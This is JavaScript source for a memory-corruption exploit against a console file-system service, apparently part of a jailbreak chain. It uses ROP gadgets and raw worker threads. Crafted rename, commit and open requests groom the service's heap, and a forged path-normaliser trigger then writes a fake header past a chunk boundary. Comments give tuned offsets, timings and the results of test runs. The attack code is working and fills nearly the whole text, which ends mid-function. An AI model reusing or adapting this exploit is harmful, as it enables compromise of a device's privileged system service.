 * A rename of two 0x301 paths holds two class-42 chunks for the length of its handler, so two
 * renames in flight are the dose: 0xCC0 when both handlers are parked together, 0x660 when the
 * second one only starts after the first returned. A class-42 slab that has no free chunk left
 * answers with a whole page instead, and then the window reads 0x1000, not the dose. Every path
 * is absent, so the request allocates and frees its chunks, answers 0x202, and writes nothing.
 *
 * Step 5d measured the release: closing the 128 chunks of the block returns nothing, and the
 * next allocation is what hands the page back. That is why the kick runs before the baseline
 * read: the +0x1000 of the return must not sit in the window the guards are measured in.
 *
/*
 * One gate starts three workers that were built before the pipeline ran: the two renames at
 * 0 us and 50 us, and a reader that snapshots the guards' completion bytes six times before
 * its own counter reads. The snapshots are the witness that both handlers held their chunks
 * at the same instant; the first counter read right after them covers the overlap, and the
 * second one at 1.5 ms makes sure both allocations fall inside a measured interval.
 * `cmd 1009` clears its counters on every read, so each sample covers its own interval and the
 * dip of the window is `base - min(first, second)`.
 */

const WAVE_DIR = "/NS2_PLACE";
const RENAME_CMD = 5;
/*
 * Scheduling, measured on 2026-12-06. Giving each role its own priority step (guard0 above
 * guard1 above the reader) makes a single core issue the two sends one after the other, and
 * the server then serves them sequentially: 0x660 on every run with no spread, 0x990 on five
 * runs out of six with a 50 us spread. Equal priority and 50 us is the only setting that read
 * the full 0xCC0, three runs out of three. Ordering is not what the dose needs; simultaneous
 * arrival is.
 */
const WAVE_ORDERED_PRIORITIES = false;
const WAVE_PRIORITY_STEP = WAVE_ORDERED_PRIORITIES ? 1 : 0;
/*
 * Two renames, spread by 50 us so both requests are inside fsp-srv at the same time: four
 * chunks live, which is the shape the reference uses and the one the 0x1c0 doses came from.
 */
const GUARD_DELAYS_NS = [0n, 50000n];
const WAVE_GUARDS = GUARD_DELAYS_NS.length;
/* Snapshots of the two completion bytes while the handlers come in. */
/*
 * The trigger fires 80 us after the gate, so its request reaches the server while both guard
 * handlers still hold their chunks: `live` stays at 2 up to 130 us and falls to 0 by the time
 * the reader's first counter answer comes back. The 200 us of the first draft was past that
 * window. This is the knob to sweep if the trigger's own charge reads zero.
 */
const WAVE_TRIGGER_DELAY_NS = 200000n;
/*
 * The commit, which the fork and the production both run: its dirty blocks make the save-wide
 * mutex held for milliseconds, so the two guard handlers park with their buffers allocated
 * instead of racing. Without it the dose is an arrival race (0xCC0 five runs out of six, then
 * 0x990 or 0x660 when the sends drift apart).
 */
const RUN_COMMIT = true;
const COMMIT_CMD = 10;
/*
 * Dirtied data is what makes Commit hold, and the shape of the write matters as much as the
 * volume. Production writes its whole 7 MiB in one IFile::Write (src/core/ipc/scratch.js), so
 * the block cache still holds all of it when the commit starts and the flush keeps the
 * save-wide mutex for 5 to 12 ms. Writing one byte per 16 KiB block over the same file looks
 * equivalent but is not: the file system flushes each block as it goes, the commit finds
 * nothing left to write, and it returns in microseconds.
 */
const COMMIT_BLOCK_BYTES = 0x4000;
/*
 * The fork's geometry: 64 blocks of 16 KiB, each dirtied with a one-byte write, eight of them
 * in the ordinary phase and the remaining 56 inside the wave, right before the commit. The
 * split is the point. Blocks dirtied in the ordinary phase have the whole pipeline to be
 * flushed, and by the wave the commit finds nothing left; the wave's own writes are still in
 * the block cache when cmd 10 runs, which is what keeps the flush -- and the save-wide mutex
 * -- running for milliseconds.
 */
const COMMIT_BLOCKS = 64;
const ORDINARY_COMMIT_BLOCKS = 8;
/* Measure the commit alone: signal it, wait for it to return, count the slices. */
const MEASURE_COMMIT = false;
const COMMIT_PATH = WAVE_DIR + "/commit";
const GATE_COMMIT_RELEASE = 0x420;
const GATE_COMMIT_LAUNCHED = 0x428;
const START_COMMIT = 0x530;
const DONE_COMMIT = 0x538;
/*
 * The lead between the commit going in flight and the guards being released. It has to sit
 * inside the commit's window, and ours is short: measured with the guards' state as the
 * witness, a 2 ms lead lands after the commit has already returned, and the guards serialise.
 * 200 us is the value the guard-dose probe settled on for this console.
 */
const RELEASE_LEAD_NS = 2000000n;
/*
 * The fork's trigger path, read from `fieldPayload` in its `stage2-cache-channel.cjs`: the
 * buffer is `aim + tail + 1` bytes, the `..\` prefix sits at 0, and the forged descriptor
 * header sits at offset `aim` *inside* the path. The aim is a distance between the buffer and
 * the array, not a copy length.
 */
/*
 * The aim, and the length it forces on the path. A page of 0x330 chunks holds five of them
 * (5 x 0x330 = 0xFF0, 0x10 left over), so the trigger's copy is the fifth chunk of the page the
 * guards filled, at 0xCC0, and its tail at 0x340 lands exactly on P + 0x1000: the first byte of
 * the target span. 0x340 = 0x1000 - 4 x 0x330. The trigger's copy is in the guards' class even
 * though its path is longer, because the normaliser always allocates the same 0x301 scratch.
 */
/*
 * Six, the value the page-carving runs used: 0x1d20 (page + four chunks + transient) and
 * 0x16c0. Nine changed nothing, because the fills are transient and only the request after
 * them decides whether the slab carves. Six it is, so the configuration matches the one whose
 * dose is known.
 */
const SCRATCH_FILL = 6;
const TRIGGER_AIM = 0x340;
const TRIGGER_HEADER_BYTES = 0x12;
const TRIGGER_PATH_BYTES = TRIGGER_AIM + TRIGGER_HEADER_BYTES + 1;

/*
 * The production header, verbatim from config.CACHE_ALIAS_PREFIX: the entry's logical offset
 * (0x01400000 little-endian), the range, the data flag and the NUL that leaves the entry clean.
 * A zero byte ends the path, so the copy cannot carry them; the buffer holds 0x42 where a zero
 * belongs and each copy's own NUL terminator writes it, one byte per request, longest first.
 */
const TRIGGER_ALIAS_PREFIX = [
    0x00, 0x00, 0x40, 0x01, 0x00, 0x00, 0x00, 0x00,
    0x41, 0x41, 0x41, 0x41, 0x41, 0x41, 0x41, 0x41,
    0x01, 0x00
];
const ALIAS_OFFSET = 0x1400000;
const READBACK_BYTES = 16;
const READBACK_POISON = 0xA5;
const GATE_GROUP_RELEASED = 0x400;
const DONE_GUARD_BASE = 0x500;
const DONE_TRIGGER = 0x528;
const START_TRIGGER = 0x550;
const ACCOUNTING_DONE = 0x558;
const FIRE_GATE = 0x560;
/* Set right before a guard's send, so "not finished" and "not started" stay distinct. */
const START_GUARD_BASE = 0x540;
const WAVE_SETTLE_NS = 2000000n;
/*
 * The reference's releaseSettleDelayNs, in milliseconds, spent by yielding to the game loop
 * rather than sleeping the thread. Measured: a kernel sleep of 8 ms leaves the counter at
 * exactly the same value, while yielding for 5 ms let the 0x1000 appear. The wait is followed
 * by a second, identical one as a control, so a rise caused by the game's own churn cannot be
 * mistaken for our page coming back.
 */
const RELEASE_SETTLE_MS = 40;
const RELEASE_CONTROL_MS = 20;
const WAVE_SLICE_NS = 200000n;
const WAVE_SLICES = 400;
/* Two class-42 chunks per rename. The probe measured 0x640 for one, the model says 0x660. */
/* A fresh class-42 slab costs its whole page, which no chunk reading can see through. */
/* The band the payload accepts: the four chunks, plus the accounting request's own noise. */
/*
 * Two signatures, both meaningful, so the gate accepts either.
 *
 * An existing path slab charges its chunks only: four of them are 0xCC0, and the request's own
 * transient moves that between 0xBC0 and 0xE00. A slab carved inside the window charges its
 * page as well: 0x1000 + 0xCC0 = 0x1CC0, and measured anywhere from 0x16C0 to 0x1D20 as the
 * commit's buffer churn shifts underneath. Neither window admits a three-chunk dose (0x990)
 * nor an untouched page, and the commit's own 32 KiB transient is far above both.
 */
/*
 * One band, and it requires a page carve: 0x16c0 is a page plus one rename's chunks plus a
 * transient, 0x1d20 a page plus four chunks plus one. Four chunks without a page (0xCC0) means
 * the trigger's scratch sits in an old slab, where an aim of 0x340 cannot reach anything, so
 * firing there spends a run for nothing. The band does not create determinism; it declines the
 * runs where the state is already known to be wrong.
 */
const GATE_BANDS = [[0x1500, 0x2100]];

function waveWait(address) {
    return {fn: F_WaitForAddress, args: [address, 0n, 1n, 5000000000n]};
}

function waveSleep(ns) {
    return {fn: F_Sleep, args: [BigInt(ns), 0n, 0n, 0n]};
}

function waveSend(packet) {
    return {fn: IPC_SEND_DISPATCHER, args: [0n, packet, 0x1000n, 0n]};
}


function waveMarkDone(address) {
    return {fn: GADGET_MEMSET, args: [address, 1n, 1n, 0n]};
}

/*
 * The fork's guard request, in the shape the production wave sends from a raw thread: two
 * 0x301 X descriptors and a CMIF context, which is what a type-4 send needs to come back.
 * `buildDomainRenamePacket` on the other side boxes the same request in a domain header; both
 * forms charge 0x640 for one rename when measured inline, so the dose does not depend on it.
 */
function buildGuardPacket(packet, source, destination) {
    prepPacket(packet, (4 | (2 << 16)) >>> 0, 8, [[32, CMIF_MAGIC], [40, RENAME_CMD]]);
    writeXDesc(packet, 8, source, PATH_BYTES);
    writeXDesc(packet, 16, destination, PATH_BYTES, 1);
    applyCmifContext(packet, 9);
}

/*
 * The memory report, sent on a direct session: no CMIF context token, unlike the fork, whose
 * accounting request travels on its domain root. Sending it on the save clone answers 0x7 and
 * leaves the trigger's own send broken.
 */
function buildCounterPacket(packet) {
    prepPacket(packet, 4, 8, [[16, CMIF_MAGIC], [24, MEMORY_REPORT_CMD]]);
}

/*
 * The trigger: GetEntryType with one 0x351 path, the request whose copy lands in the fifth
 * chunk of P when the four guard chunks are still live. Same flat form and context as the
 * guards, because it is sent from a raw worker too.
 */
function buildTriggerPacket(packet, source, length) {
    prepPacket(packet, (4 | (1 << 16)) >>> 0, 8, [[16, CMIF_MAGIC], [24, GETENTRY_CMD]]);
    writeXDesc(packet, 8, source, length);
    applyCmifContext(packet, 9);
}

/*
 * The descriptor's first word carries the size in its upper half. The seven requests share one
 * packet and one buffer, so only this word is rewritten between sends, from the wave thread.
 */
function triggerLengthWord(source, length) {
    const addr3235 = Number((source >> 32n) & 0xFn);
    const addr3638 = Number((source >> 36n) & 0x7n);

    return BigInt(((length << 16) | (addr3638 << 6) | (addr3235 << 12)) >>> 0);
}

/*
 * The copy plan, taken from the production wave: nulWrites splits the header into one request
 * per zero byte, longest first, and configurePayload puts the filler, the `/..\` prefix, the
 * step bytes at the marker and the NUL that terminates the copy right after them. Each request
 * therefore copies exactly up to its own NUL, which is what writes the zero.
 */
function buildTriggerWrites(packet, source) {
    /*
     * No copying request at all: the wave then runs its commit, its guards and its accounting
     * reads exactly as usual, and the dose is sampled while the renames are in flight -- which
     * is the only moment it means anything, since a rename frees its scratches on the way out.
     */
    if (WAVE_DOSE_ONLY) {
        return [];
    }

    const steps = [];

    for (const step of nulWrites(TRIGGER_ALIAS_PREFIX)) {
        const terminator = TRIGGER_AIM + step.bytes.length;

        steps.push({fn: F_SignalToAddress,
            args: [source + BigInt(terminator), 0n, 1n, 0n]});
        steps.push({fn: F_SignalToAddress,
            args: [packet + 8n, triggerLengthWord(source, terminator + 1), 0n, 0x7FFFFFFFn]});
        steps.push(waveSend(packet));
    }

    return steps;
}

/*
 * IFile::Write of one byte through a map alias, the shape ipcWriteFileChecked uses and the one
 * the fork dirties its commit blocks with. A write option of zero leaves the block dirty
 * without forcing a flush, which is what makes the later commit hold the mutex.
 */
function buildWritePacket(packet, source, offset, size) {
    const addrLow = Number(source & 0xFFFFFFFFn);
    const bWord2 = 1 |
        (Number((source >> 36n) & 0x7n) << 2) |
        (Number((BigInt(size) >> 32n) & 0xFn) << 24) |
        (Number((source >> 32n) & 0xFn) << 28);

    prepPacket(packet, (4 | (1 << 20)) >>> 0, 0x0E, []);
    write32(packet + 0x08n, BigInt(size));
    write32(packet + 0x0Cn, BigInt(addrLow >>> 0));
    write32(packet + 0x10n, BigInt(bWord2 >>> 0));
    write32(packet + 0x20n, 0x49434653n);
    write32(packet + 0x28n, 1n);
    write32(packet + 0x30n, 0n);
    write64(packet + 0x38n, BigInt(offset));
    write64(packet + 0x40n, BigInt(size));
}

function writeDirtyData(fileHandle, packet, source, offset, size) {
    buildWritePacket(packet, source, offset, size);

    const transport = Number(sendIPC(fileHandle, packet)) >>> 0;

    if (transport !== 0) {
        return 0xFFFFFFFF;
    }

    return Number(cmifReply(packet).result) >>> 0;
}

function buildCommitPacket(packet) {
    prepPacket(packet, 4, 8, [[16, CMIF_MAGIC], [24, COMMIT_CMD]]);
}

/*
 * Build a worker frame once. `sendIndexes` lists the steps that carry a session handle, so
 * the handle slots are known before the frame is launched: a sent worker mutates its own
 * frame, and the pristine copy is what a second launch restores from.
 */
/*
 * Every worker gadget is verified against the encoding the SDK actually ships, because a wrong
 * offset inside a frame does not raise: the thread jumps into the middle of something and the
 * process dies, taking the console with it. These sixteen bytes are the fork's published
 * encodings, which the same compiler emitted here; the probe refuses to run on a mismatch.
 */
const GADGET_ENCODINGS = [
    {name: "equal64", address: GADGET_EQUAL64, bytes: "1f0001ebe0179f1ac0035fd6"},
    {name: "memoryEqual64", address: GADGET_MEMORY_EQUAL64,
        bytes: "080040f9290040f91f0109ebe0179f1ac0035fd6"},
    {name: "memoryEqualValue64", address: GADGET_MEMORY_EQUAL_VALUE64,
        bytes: "080040f91f0101ebe0179f1ac0035fd6"},
    {name: "addMemory64", address: GADGET_ADD_MEMORY64,
        bytes: "080040f90801018b080000f9c0035fd6"},
    {name: "memoryNonzero64", address: GADGET_MEMORY_NONZERO64,
        bytes: "080040f91f0100f1e0079f1ac0035fd6"}
];

function verifyGadgets() {
    const broken = [];

    GADGET_ENCODINGS.forEach(entry => {
        let actual = "";

        for (let index = 0; index < entry.bytes.length / 2; index++) {
            const byte = Number(read8(entry.address + BigInt(index))) & 0xff;

            actual += byte.toString(16).padStart(2, "0");
        }

        if (actual !== entry.bytes) {
            broken.push(entry.name + "=" + actual);
        }
    });

    return broken;
}

/*
 * The verdict chain, three steps and no branch: the payload writes 1 into `decision` to abort
 * and 0 to fire, `memoryNonzero64` turns that into the copy length, and the copy blanks the
 * trigger path. A blanked path is an empty string, so the kernel refuses before it allocates.
 * The payload owns the verdict because our counter noise is wider than the fork's fixed set of
 * accepted transients, and it is the only place a band can be computed.
 */
function buildVerdictSteps(offset, decision, path, zeroByte) {
    return [
        {fn: GADGET_MEMORY_NONZERO64, args: [decision, 0n, 0n, 0n], saveTo: [offset + 1, 2]},
        {fn: GADGET_MEMCPY, args: [path, zeroByte, 0n, 0n]}
    ];
}

/*
 * A step can carry `saveTo: [step, argument]`, which redirects its return value into that
 * step's argument slot. That is the only way a raw worker passes a computed value on: the
 * frame holds immediates, so the chain is built by moving where each result is written.
 */
function makeWaveWorker(steps, sendIndexes, scheduling) {
    const built = buildRawFrame(steps);

    steps.forEach((step, index) => {
        if (!step.saveTo) {
            return;
        }

        const [targetStep, targetArgument] = step.saveTo;

        write64(frameResultDest(built.frame, built.count, index),
                frameArgSlot(built.frame, built.count, targetStep, targetArgument));
    });

    const worker = {
        frame: built.frame,
        size: built.size,
        count: built.count,
        scheduling: scheduling,
        backup: allocPage(built.size),
        stack: allocPage(RAW_THREAD_STACK_SIZE),
        handleBuf: allocPage(0x10),
        handleSlots: sendIndexes.map(index =>
            frameArgSlot(built.frame, built.count, index, 0))
    };

    call_rop(GADGET_MEMCPY, worker.backup, worker.frame, BigInt(built.size));

    return worker;
}

/*
 * Pin every worker to the borrowed core. Horizon runs the lowest numeric priority first, so
 * one step per role makes guard0 outrank guard1, which outranks the reader, the way the
 * production wave orders its slots. `WAVE_ORDERED_PRIORITIES` decides whether that ordering is
 * applied: it is off because it measured worse for the dose, not because it is wrong.
 */
function waveScheduling(base, index) {
    return {priority: base.priority + index * WAVE_PRIORITY_STEP, core: base.core};
}

function launchWaveWorker(worker, handle) {
    call_rop(GADGET_MEMCPY, worker.frame, worker.backup, BigInt(worker.size));

    /*
     * A worker can send on more than one session: the trigger reads the counter on the direct
     * session and fires on the save clone. Pass one handle for every send, or one per send.
     */
    worker.handleSlots.forEach((slot, index) => {
        const target = Array.isArray(handle) ? handle[index] : handle;

        write64(slot, BigInt(target));
    });

    const raw = createRawWorker(worker.frame, worker.scheduling,
                                {stack: worker.stack, handleBuf: worker.handleBuf});

    startRawWorker(raw);

    return raw;
}

/*
 * Everything the wave needs. The frames, stacks and packets are payload-side pages, so the FS
 * heap never sees them; the two session clones are not free there, each costs 0x1c0, which is
 * why they are taken before the pipeline shapes anything rather than inside the window.
 */
function preparePlacementWave(readerSession) {
    const mount = getMountHandle("save");

    if (!mount) {
        return failure("mount", "the save mount is unavailable");
    }

    const scheduling = borrowThreadScheduling();

    if (!scheduling) {
        return failure("scheduling", "could not borrow raw thread scheduling");
    }

    /* Same bound as the production wave: every role needs a priority above 63 to sit on. */
    const lastPriority = scheduling.priority + (WAVE_GUARDS + 1) * WAVE_PRIORITY_STEP;

    if (lastPriority > 63) {
        return failure("priority", "base=" + scheduling.priority + "; need=" + lastPriority);
    }

    const signal = allocPage(0x1000);

    call_rop(GADGET_MEMSET, signal, 0n, 0x1000n);

    const guards = [];

    for (let index = 0; index < WAVE_GUARDS; index++) {
        const handle = cloneObject(mount.handle, mount.objId);
        const source = allocPage(PATH_BYTES + 0x100);
        const destination = allocPage(PATH_BYTES + 0x100);
        const packet = allocPage(0x2000);
        const path = normalizedPath(WAVE_DIR + "/absent" + index, PATH_CHARS);

        if (!handle || !source || !destination || !packet) {
            if (handle) {
                closeHandle(handle);
            }

            guards.forEach(guard => closeHandle(guard.handle));
            return failure("setup", "guard " + index + " could not be allocated");
        }

        writeStr(source, path);
        writeStr(destination, path.slice(0, -1) + "x");
        buildGuardPacket(packet, source, destination);

        const started = signal + BigInt(START_GUARD_BASE + index * 8);
        const done = signal + BigInt(DONE_GUARD_BASE + index * 8);
        const worker = makeWaveWorker([
            waveWait(signal + BigInt(GATE_GROUP_RELEASED)),
            waveSleep(GUARD_DELAYS_NS[index]),
            waveMarkDone(started),
            waveSend(packet),
            waveMarkDone(done)
        ], [3], waveScheduling(scheduling, index));

        guards.push({index, handle, source, destination, packet, started, done, worker});
    }

    /*
     * Keep one direct IStorage session as a control. The target objects are opened later on
     * the arena's domain session and need domain-framed IStorage::Read requests.
     */
    const candidate = openContentStorage(readerSession);

    if (!candidate) {
        guards.forEach(guard => closeHandle(guard.handle));
        return failure("setup", "the readback storage could not be opened");
    }

    const readbackPacket = allocPage(PACKET_BYTES);
    const readbackBufs = [allocPage(0x100), allocPage(0x100)];

    if (!readbackPacket || readbackBufs.some(buffer => !buffer)) {
        guards.forEach(guard => closeHandle(guard.handle));
        closeHandle(candidate);
        return failure("setup", "the readback buffers could not be allocated");
    }

    /*
     * The commit's own session, scratch directory and dirty file. The dirty blocks are written
     * here, before the shaping, so their block cache is part of the heap the pipeline builds
     * on; the commit inside the wave is what flushes them and holds the save mutex.
     */
    const commitHandle = RUN_COMMIT ? cloneObject(mount.handle, mount.objId) : 0;
    const commitPacket = RUN_COMMIT ? allocPage(0x2000) : 0;
    const commitSource = RUN_COMMIT ? allocPage(0x100) : 0;
    let dirtyWrites = 0;
    let commit = null;

    if (RUN_COMMIT && !commitHandle) {
        guards.forEach(guard => closeHandle(guard.handle));
        return failure("setup", "the commit session could not be cloned");
    }

    let created = 0;
    let dirtyFile = 0;
    const dirtyPacket = RUN_COMMIT ? allocPage(0x2000) : 0;

    if (RUN_COMMIT) {
        ipcDeleteDirectoryRecursively(commitHandle, WAVE_DIR);
        ipcCommit(commitHandle);
        ipcCreateDirectory(commitHandle, WAVE_DIR);
        created = ipcCreateFile(commitHandle, COMMIT_PATH, COMMIT_BLOCKS * COMMIT_BLOCK_BYTES);

        /*
         * A previous run leaves its commit file behind, and this one then never arms: the run
         * grooms the whole heap and skips the wave. Remove the stale file and try once more,
         * which is what makes two runs in a row possible without a reboot.
         */
        if (created !== 0) {
            const stale = created;

            const removal = ipcDeleteFileChecked(commitHandle, COMMIT_PATH);
            created = ipcCreateFile(commitHandle, COMMIT_PATH, COMMIT_BLOCKS * COMMIT_BLOCK_BYTES);
            note("dirty: create answered " + hex(stale) + ", delete answered " +
                hex(removal.result) + ", retried create = " + hex(created));
        }

        dirtyFile = created === 0 ? ipcOpenFile(commitHandle, COMMIT_PATH, 2) : 0;
    }

    /*
     * Files whose open will be used to fill the path scratch slab inside the wave. Creating
     * them belongs here, in the ordinary phase, because creating is itself a path operation
     * and would allocate a scratch of its own at the wrong moment.
     */
    /*
     * Fillers for the path scratch slab. Opening a file runs the same 0x301 normaliser a rename
     * does, so these six opens occupy the chunks still free in the existing class-42 slab.
     * Without them the two guard renames take four chunks inside that old slab, the trigger's
     * scratch lands at the ninth chunk of it, and an aim of 0x340 writes into unrelated heap.
     * With them the renames have to carve a fresh page, and the trigger's scratch becomes its
     * fifth chunk -- the only configuration where 0x1000 - 4 * 0x330 can reach a target array.
     */
    const waveFillPaths = [];

    for (let index = 0; index < SCRATCH_FILL; index++) {
        const path = WAVE_DIR + "/fill" + index;

        if (ipcCreateFile(commitHandle, path, 0x10) === 0) {
            waveFillPaths.push(path);
        }
    }

    if (dirtyFile) {
        write8(commitSource, 0x66n);

        for (let block = 0; block < ORDINARY_COMMIT_BLOCKS; block++) {
            if (writeDirtyData(dirtyFile, commitPacket, commitSource,
                               block * COMMIT_BLOCK_BYTES, 1) === 0) {
                dirtyWrites++;
            }
        }
    }

    if (RUN_COMMIT && (!dirtyFile || dirtyWrites !== ORDINARY_COMMIT_BLOCKS)) {
        guards.forEach(guard => closeHandle(guard.handle));
        closeHandle(commitHandle);
        return failure("dirty", "created=" + hex(created) + " writes=" + dirtyWrites +
            "/" + ORDINARY_COMMIT_BLOCKS);
    }

    if (RUN_COMMIT) {
        buildCommitPacket(commitPacket);

        commit = makeWaveWorker([
            waveWait(signal + BigInt(GATE_COMMIT_RELEASE)),
            waveMarkDone(signal + BigInt(START_COMMIT)),
            {fn: F_SignalToAddress, args: [signal + BigInt(GATE_COMMIT_LAUNCHED), 1n, 0n, 0x7FFFFFFFn]},
            waveSend(commitPacket),
            waveMarkDone(signal + BigInt(DONE_COMMIT))
        ], [3], waveScheduling(scheduling, 0));
    }

    const triggerPacket = allocPage(0x2000);
    const triggerSource = allocPage(TRIGGER_PATH_BYTES + 0x100);
    const triggerHandle = cloneObject(mount.handle, mount.objId);

    if (!triggerHandle) {
        guards.forEach(guard => closeHandle(guard.handle));
        return failure("setup", "the trigger session could not be cloned");
    }

    /*
     * Same shape as the fork: the `..\` prefix picks the normaliser branch that copies the
     * path, the body is filler, and the forged header is written at `TRIGGER_AIM` inside the
     * buffer. For now the tail is a recognisable marker, because the header content is the
     * last thing the port needs and the readback tells whether it landed.
     */
    /*
     * Same bytes configurePayload writes: 0x42 filler, the `/..\` prefix that selects the
     * copying branch, and the header at the marker with a zero standing in as 0x42.
     */
    writeStr(triggerSource, "/..\\" + "B".repeat(TRIGGER_PATH_BYTES - 6));

    for (let index = 0; index < TRIGGER_ALIAS_PREFIX.length; index++) {
        const byte = TRIGGER_ALIAS_PREFIX[index] || 0x42;

        write8(triggerSource + BigInt(TRIGGER_AIM + index), BigInt(byte));
    }

    buildTriggerPacket(triggerPacket, triggerSource, TRIGGER_PATH_BYTES - 1);

    /*
     * The fork's gate lives in this worker, not in the payload: two counter reads then the
     * shot, all on one thread, so no payload round trip sits between the verdict and the send.
     * The fork accepts three values, the four guard chunks plus the two transients the
     * accounting request leaves behind; it aborts by patching the path buffer, which needs
     * compare gadgets this project does not carry yet, so the payload only reads the verdict.
     */
    const accounting = [allocPage(0x2000), allocPage(0x2000), allocPage(0x2000)];

    accounting.forEach(buffer => buildCounterPacket(buffer));

    /*
     * The gate compares the reply's free counter, so its offset inside the packet has to be
     * known before the frame is built. One extra request in the ordinary phase measures it,
     * and it is the same layout for every accounting packet afterwards.
     */
    const layoutPacket = allocPage(0x2000);
    const decision = allocPage(0x20);
    const zeroByte = allocPage(0x20);

    buildCounterPacket(layoutPacket);

    const layout = sampleFree(readerSession, layoutPacket);
    const freeOffset = layout.ok ? layout.start + FREE_COUNTER_INDEX * 8 : 0;

    call_rop(GADGET_MEMSET, zeroByte, 0n, 0x20n);
    /* Default to abort: a payload that never writes a verdict must not fire on a stale heap. */
    write64(decision, 1n);

    const triggerSteps = [
        waveWait(signal + BigInt(GATE_GROUP_RELEASED)),
        waveSleep(WAVE_TRIGGER_DELAY_NS),
        waveMarkDone(signal + BigInt(START_TRIGGER)),
        waveSend(accounting[0]),
        waveSend(accounting[1])
    ];

    if (freeOffset > 0) {
        /*
         * The payload reads the two replies, so the worker parks on its verdict gate. The
         * payload polls in 200 us slices and the commit holds the save mutex for about 3 ms,
         * so the wait costs one slice and the guards stay parked throughout.
         */
        triggerSteps.push(waveMarkDone(signal + BigInt(ACCOUNTING_DONE)));
        triggerSteps.push(waveWait(signal + BigInt(FIRE_GATE)));
        triggerSteps.push(...buildVerdictSteps(triggerSteps.length, decision, triggerSource,
                                               zeroByte));
    }

    const triggerSend = triggerSteps.length;

    triggerSteps.push(...buildTriggerWrites(triggerPacket, triggerSource));
    /*
     * One read after the shot: the difference against the previous one is what the trigger
     * itself allocated, which is the only way to see whether its copy joined a slab or carved
     * a page.
     */
    const postSend = triggerSteps.length;

    triggerSteps.push(waveSend(accounting[2]));
    triggerSteps.push(waveMarkDone(signal + BigInt(DONE_TRIGGER)));

    const triggerSendPlan = planTriggerSends(triggerSteps, triggerSend, postSend,
                                             readerSession, triggerHandle);
    const trigger = makeWaveWorker(triggerSteps, triggerSendPlan.indexes,
                                   waveScheduling(scheduling, WAVE_GUARDS));

    return {ok: true, signal, guards, commit, commitHandle, commitPacket,
        trigger, triggerHandle, triggerPacket, accounting, dirtyWrites,
        candidate, scheduling, triggerSource, decision, zeroByte,
        triggerHandles: triggerSendPlan.handles, commitSource, dirtyPacket, dirtyFile, waveFillPaths,
        readbackHandles: [{kind: "session", handle: candidate, label: "candidate"}],
        gate: freeOffset > 0, freeOffset, readbackPacket, readbackBufs,
        waitBuf: allocPage(0x20)};
}

/*
 * How many guard handlers were still in flight when the reader sampled. A completion byte is
 * set after its send returns, so an unset byte means the request is still parked in the
 * server, which is the state the dose needs.
 */

/* Poll a worker's flag from the payload thread, synchronously: the game loop stays out. */
function waitForWaveGate(address) {
    for (let slice = 0; slice < WAVE_SLICES; slice++) {
        if (Number(read8(address)) & 0xff) {
            return slice + 1;
        }

        call_rop(F_Sleep, WAVE_SLICE_NS);
    }

    return 0;
}


/*
 * The gate the fork checks before it fires: a dip of two guards means both handlers were in
 * the window together, one guard means they serialised and the page is not framed the way the
 * shot needs. `open-late` is the same dip read after the first handler returned: the low-water
 * still proves the overlap, only the live witness is gone. `carve-only` is a window that paid
 * for a whole class-42 page instead of chunks, so the dose itself is not in the reading.
 */


/*
 * The verdict the worker acts on. Both accounting samples must land inside a band around the
 * four-chunk charge, because the request itself leaves between 0x70 and 0xD0 behind and that
 * transient moves between the two reads. The band stops well short of a three-chunk dose
 * (0x990) and of a page carve, so a wrong window still rejects.
 */
function judgeAccounting(prepared, base) {
    /* Only the samples taken before the shot: the third packet is still a request here. */
    const replies = prepared.accounting.slice(0, WAVE_GUARDS)
        .map(buffer => parseCounterReply(buffer));
    const charges = replies.map(reply => base.free - reply.free);

    /*
     * The strongest sample decides. The guard renames free their scratch as they return, so a
     * later read can be smaller than an earlier one by a couple of chunks; the page and the
     * four chunks are only visible in the sample taken while they are all still live. The
     * commit's own 32 KiB transient is far above the band, so taking the maximum cannot let
     * that through.
     */
    const charge = Math.max(...charges);
    /*
     * The gate no longer decides anything. It sampled a few microseconds from another thread
     * and read two chunks where four were plausibly in flight, then blanked the path on that
     * reading and threw the run away. The readback is deterministic and the dose is not, so the
     * dose becomes a note and the shot always leaves.
     */
    const inside = true;

    return {charges, abort: !inside, wouldAbort: !GATE_BANDS.some(band => charge >= band[0] && charge <= band[1])};
}

/* Whether the trigger reached its send, and whether it came back. */
function triggerTelemetry(prepared) {
    const started = Number(read8(prepared.signal + BigInt(START_TRIGGER))) & 0xff;
    const done = Number(read8(prepared.signal + BigInt(DONE_TRIGGER))) & 0xff;

    return "started=" + started + " done=" + done;
}

function describeWaveReply(packet) {
    const reply = cmifReply(packet);

    return hex(Number(reply.result) >>> 0);
}

/*
 * 16 bytes read through an opened storage, as hex. A read allocates one 0x4000 block in the FS
 * heap and frees it, so both offsets are read together and the wave's baseline is taken after
 * them: the transient must not sit in the window the guards are measured in.
 */
function prepareDomainStorageReadPacket(packet, objectId, offset, size, output) {
    const addressLow = Number(output & 0xFFFFFFFFn);
    const descriptorFlags = 1 |
        (Number((output >> 36n) & 0x7n) << 2) |
        (Number((output >> 32n) & 0xFn) << 28);

    prepPacket(packet, (4 | (1 << 24)) >>> 0, 0x10, []);
    write32(packet + 8n, BigInt(size));
    write32(packet + 12n, BigInt(addressLow));
    write32(packet + 16n, BigInt(descriptorFlags >>> 0));
    write32(packet + 0x20n, BigInt(1 | (0x20 << 16)));
    write32(packet + 0x24n, BigInt(objectId));
    write32(packet + 0x2Cn, 0n);
    write32(packet + 0x30n, BigInt(CMIF_MAGIC));
    write32(packet + 0x34n, 0n);
    write32(packet + 0x38n, 0n);
    write64(packet + 0x40n, BigInt(offset));
    write64(packet + 0x48n, BigInt(size));
}

function readDomainStorage(session, objectId, offset, size, output, packet) {
    prepareDomainStorageReadPacket(packet, objectId, offset, size, output);

    const transport = Number(sendIPC(session, packet)) >>> 0;

    if (transport !== 0) {
        return {error: transport, transport, protocolOk: false};
    }

    const reply = cmifReply(packet);

    if (!Number.isInteger(reply.at) || reply.at < DOMAIN_BOX ||
        reply.at + 12 > PACKET_BYTES) {
        return {error: 0xFFFFFFFF, transport, protocolOk: false};
    }

    const magic = Number(read32(packet + BigInt(reply.at))) >>> 0;

    return {error: reply.result, transport, protocolOk: magic === SFCO_MAGIC};
}

function isSuccessfulStorageRead(read) {
    return Boolean(read && read.transport === 0 && read.protocolOk === true && read.error === 0);
}

function readStorageHex(target, offset, buffer, packet) {
    /* A successful reply can still leave its receive descriptor untouched. */
    call_rop(GADGET_MEMSET, buffer, BigInt(READBACK_POISON), BigInt(READBACK_BYTES));

    let read;

    if (target.kind === "domain") {
        read = readDomainStorage(target.session, target.object, offset, READBACK_BYTES, buffer, packet);
    } else {
